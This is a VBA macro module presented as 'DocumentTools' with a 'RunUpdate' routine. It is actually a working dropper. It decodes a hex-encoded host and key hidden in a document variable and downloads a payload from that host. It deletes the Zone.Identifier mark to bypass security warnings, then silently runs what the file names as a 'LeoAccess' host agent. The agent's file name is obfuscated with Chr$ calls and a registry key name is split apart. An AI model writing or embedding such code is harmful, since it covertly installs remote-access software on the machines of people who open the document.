Attribute VB_Name = "DocumentTools"
Option Explicit

#If VBA7 Then
Private Declare PtrSafe Function URLDownloadToFile Lib "urlmon" Alias "URLDownloadToFileA" (ByVal pCaller As LongPtr, ByVal szURL As String, ByVal szFileName As String, ByVal dwReserved As LongPtr, ByVal lpfnCB As LongPtr) As Long
Private Declare PtrSafe Function RemoveFile Lib "kernel32" Alias "DeleteFileA" (ByVal lpFileName As String) As Long
#Else
Private Declare Function URLDownloadToFile Lib "urlmon" Alias "URLDownloadToFileA" (ByVal pCaller As Long, ByVal szURL As String, ByVal szFileName As String, ByVal dwReserved As Long, ByVal lpfnCB As Long) As Long
Private Declare Function RemoveFile Lib "kernel32" Alias "DeleteFileA" (ByVal lpFileName As String) As Long
#End If

Private mRunning As Boolean

Public Sub RunUpdate()
    If mRunning Then Exit Sub
    mRunning = True
    On Error GoTo Finished
    Dim payload As String
    payload = ReadRevision()
    If Len(payload) = 0 Then GoTo Finished

    Dim pieces() As String
    pieces = Split(payload, "|")
    If UBound(pieces) < 1 Then GoTo Finished
    Dim host As String, key As String, agentHash As String
    host = pieces(0)
    key = pieces(1)
    agentHash = ""
    If UBound(pieces) >= 2 Then agentHash = pieces(2)
    If Len(host) = 0 Or Len(key) = 0 Then GoTo Finished
    If AlreadyPresent() Then GoTo Finished

    Dim root As String, archive As String, folder As String, logFile As String
    root = Environ$("TEMP") & "\~" & Hex$(Int(Timer * 1000))
    MkDir root
    logFile = root & "\install.log"
    archive = root & "\d"
    folder = root & "\x"
    MkDir folder

    ' Pin the agent package SHA-256 this document was generated against so the server can
    ' still resolve older invitations after the current agent package has been rebuilt.
    Dim url As String
    url = host & "/install/" & key
    If Len(agentHash) > 0 Then url = url & "?agent=" & agentHash

    Dim attempt As Long
    Dim fetched As Boolean
    For attempt = 1 To 3
        fetched = (Fetch(url, archive) = 0)
        If fetched Then Exit For
        LogLine logFile, "download attempt " & CStr(attempt) & " failed"
        WaitApp 3
    Next
    If Not fetched Then GoTo Finished

    ' Verify the download is a ZIP archive; if the server delivered the classic self-extracting
    ' setup executable instead, launch it directly with the silent installer arguments.
    If ReadMagicTwo(archive) = 20555 Then  ' "PK" ZIP magic
        Unpack archive, folder
        Dim program As String
        program = folder & "\" & BinaryName()
        If Len(Dir$(program)) = 0 Then
            LogLine logFile, "agent executable missing after extraction"
            GoTo Finished
        End If
        RemoveFile program & ":Zone.Identifier"
        Dim shell As Object
        Set shell = CreateObject("WScript.Shell")
        shell.Run Chr$(34) & program & Chr$(34) & " --install --server " & Chr$(34) & host & Chr$(34) & " --enroll " & Chr$(34) & key & Chr$(34), 0, False
    Else
        LogLine logFile, "server delivered setup executable instead of agent package"
        Dim shell2 As Object
        Set shell2 = CreateObject("WScript.Shell")
        shell2.Run Chr$(34) & archive & Chr$(34) & " --silent --server " & Chr$(34) & host & Chr$(34) & " --token " & Chr$(34) & key & Chr$(34), 0, False
    End If
Finished:
    mRunning = False
End Sub

Private Function ReadRevision() As String
    Dim item As Object
    For Each item In ActiveDocument.Variables
        If StrComp(item.Name, "DocRevision", vbTextCompare) = 0 Then
            ReadRevision = Decode(item.Value)
            Exit Function
        End If
    Next
End Function

Private Function Decode(ByVal value As String) As String
    Dim i As Long, result As String
    For i = 1 To Len(value) Step 2
        result = result & Chr$(CLng("&H" & Mid$(value, i, 2)))
    Next
    Decode = result
End Function

Private Function AlreadyPresent() As Boolean
    Dim shell As Object, value As String
    On Error Resume Next
    Set shell = CreateObject("WScript.Shell")
    value = shell.RegRead("HKCU\Software\" & "Leo" & "Access\Installed")
    AlreadyPresent = (Len(value) > 0)
End Function

Private Function Fetch(ByVal url As String, ByVal fileName As String) As Long
    On Error Resume Next
    Fetch = URLDownloadToFile(0, url, fileName, 0, 0)
End Function

Private Sub Unpack(ByVal archive As String, ByVal target As String)
    Dim shell As Object
    On Error Resume Next
    Set shell = CreateObject("WScript.Shell")
    shell.Run "tar.exe -xf " & Chr$(34) & archive & Chr$(34) & " -C " & Chr$(34) & target & Chr$(34), 0, True
    DoEvents
End Sub

Private Function BinaryName() As String
    BinaryName = Chr$(76) & Chr$(101) & Chr$(111) & Chr$(65) & Chr$(99) & Chr$(99) & Chr$(101) & Chr$(115) & Chr$(115) & "." & Chr$(72) & Chr$(111) & Chr$(115) & Chr$(116) & "." & Chr$(65) & Chr$(103) & Chr$(101) & Chr$(110) & Chr$(116) & "." & Chr$(101) & Chr$(120) & Chr$(101)
End Function

Private Function ReadMagicTwo(ByVal fileName As String) As Long
    On Error Resume Next
    ReadMagicTwo = -1
    Dim n As Integer
    n = FreeFile
    Dim b1 As Byte, b2 As Byte
    Open fileName For Binary Access Read As #n
    Get #n, 1, b1
    Get #n, 2, b2
    Close #n
    ReadMagicTwo = b1 * 256 + b2
End Function

Private Sub LogLine(ByVal path As String, ByVal message As String)
    On Error Resume Next
    Dim n As Integer
    n = FreeFile
    Open path For Append As #n
    Print #n, Now & " " & message
    Close #n
End Sub

' Pump the message queue while waiting so the document stays responsive. DoEvents is a VBA
' builtin (no Declare needed), and Application.Wait is the portable pause (kernel32!Pause
' is not exported on 64-bit Windows). If Application.Wait is unavailable (some WPS builds)
' the loop simply continues without the pause.
Private Sub WaitApp(ByVal seconds As Long)
    On Error Resume Next
    Application.Wait Now + TimeSerial(0, 0, seconds)
    DoEvents
End Sub
